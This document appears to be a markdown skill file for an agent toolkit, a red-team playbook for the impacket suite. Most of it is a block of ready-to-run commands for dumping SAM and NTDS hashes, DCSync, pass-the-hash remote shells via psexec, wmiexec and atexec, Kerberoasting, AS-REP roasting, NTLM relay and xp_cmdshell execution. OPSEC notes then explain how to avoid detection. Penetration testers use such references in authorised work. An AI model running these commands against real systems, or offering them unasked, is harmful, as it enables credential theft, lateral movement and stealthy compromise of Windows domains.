---
name: "impacket-suite"
description: "Python-based Windows protocol attack toolkit for secretsdump, psexec, wmiexec, SMB relay, and more."
tags: ["red-team", "windows", "lateral-movement", "credential-extraction", "post-exploitation"]
---
# impacket-suite
Comprehensive Python suite for attacking Windows protocols — SMB, MSRPC, Kerberos, LDAP, MSSQL. Core tools: secretsdump, psexec, wmiexec, smbclient, GetUserSPNs, ntlmrelayx.

## When to use
- "Lateral movement" / "dump domain hashes" / "remote command execution" / "SMB relay"
- Running remote commands on Windows hosts via SMB/WMI
- Dumping SAM/NTDS.dit remotely with secretsdump
- Kerberoasting with GetUserSPNs
- NTLM relay attacks with ntlmrelayx
- Pass-the-Hash remote execution

## Prerequisites
- Path: `D:\GoBag\09_SOFTWARE\Security_Tools\impacket\`
- Python 3.x required; run scripts from the impacket directory or install via pip
- Install: `pip install impacket` or `pip install D:\GoBag\09_SOFTWARE\Security_Tools\impacket\impacket-*.whl`
- Most tools require valid credentials OR a hash for Pass-the-Hash
- SMB-based tools need port 445 open to target
- ⚠️ MODERATE-HIGH detection — SMB execution tools trigger Windows event logs

## Core commands

```powershell
# Set working directory
cd "D:\GoBag\09_SOFTWARE\Security_Tools\impacket\examples"

# --- SECRETSDUMP — Remote hash/secret extraction ---

# Dump all hashes from remote machine (requires admin)
python secretsdump.py DOMAIN/Administrator:Password@192.168.1.100

# Dump with NTLM hash (Pass-the-Hash)
python secretsdump.py -hashes :NTLM_HASH_HERE DOMAIN/Administrator@192.168.1.100

# Dump NTDS.dit from DC (DCSync equivalent)
python secretsdump.py DOMAIN/Administrator:Password@DC_IP -just-dc

# Dump just NTLM hashes from NTDS
python secretsdump.py DOMAIN/Administrator:Password@DC_IP -just-dc-ntlm

# --- PSEXEC — Remote SYSTEM shell via SMB service ---

# Interactive shell (spawns cmd.exe as SYSTEM)
python psexec.py DOMAIN/Administrator:Password@192.168.1.100

# Pass-the-Hash
python psexec.py -hashes :NTLM_HASH DOMAIN/Administrator@192.168.1.100

# Run single command
python psexec.py DOMAIN/Administrator:Password@192.168.1.100 cmd.exe /c "whoami"

# --- WMIEXEC — Stealthier remote execution via WMI ---

# Interactive shell (no service install — stealthier than psexec)
python wmiexec.py DOMAIN/Administrator:Password@192.168.1.100

# Pass-the-Hash
python wmiexec.py -hashes :NTLM_HASH DOMAIN/Administrator@192.168.1.100

# Non-interactive command
python wmiexec.py DOMAIN/Administrator:Password@192.168.1.100 "ipconfig /all"

# --- SMBCLIENT — Browse/transfer files over SMB ---

# List shares
python smbclient.py DOMAIN/Administrator:Password@192.168.1.100

# --- ATEXEC — Remote command via Task Scheduler ---

python atexec.py DOMAIN/Administrator:Password@192.168.1.100 "whoami > C:\temp\out.txt"

# --- KERBEROASTING — GetUserSPNs ---

# List all Kerberoastable accounts
python GetUserSPNs.py DOMAIN/user:Password -dc-ip DC_IP

# Request TGS tickets for cracking
python GetUserSPNs.py DOMAIN/user:Password -dc-ip DC_IP -request -outputfile C:\temp\kerberoast.hashes

# --- AS-REP ROASTING — GetNPUsers ---

# Find AS-REP roastable accounts and get hashes
python GetNPUsers.py DOMAIN/ -usersfile C:\temp\users.txt -dc-ip DC_IP -no-pass -format hashcat

# --- NTLM RELAY — ntlmrelayx ---

# Relay to SMB (capture and relay incoming NTLM auth to target)
python ntlmrelayx.py -t smb://192.168.1.100 -smb2support

# Relay to LDAP (add computer to domain)
python ntlmrelayx.py -t ldap://DC_IP --delegate-access

# --- MSSQL — mssqlclient ---

# Connect to MSSQL
python mssqlclient.py DOMAIN/sa:Password@192.168.1.100 -windows-auth

# Enable xp_cmdshell and run command
# SQL> EXEC xp_cmdshell 'whoami';
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\impacket\`

## OPSEC notes
- psexec creates a Windows service + random binary on disk — high detection risk
- wmiexec is fileless (no disk write) and stealthier than psexec
- secretsdump triggers Security event 4662 (DCSync) and SMB event logs
- ntlmrelayx requires NTLM auth to be forwarded to you (e.g., via Responder)
- SMB signing enabled on DC prevents relay attacks — check with `nmap --script smb2-security-mode`
- Always use wmiexec over psexec when stealth matters
- Kerberoast hashes are offline-crackable — no target interaction after ticket collection

## Keychain keys needed
- None

## Related skills
- mimikatz-dump
- bloodhound-ad
- responder-poison
- evil-winrm
- hashcat-crack
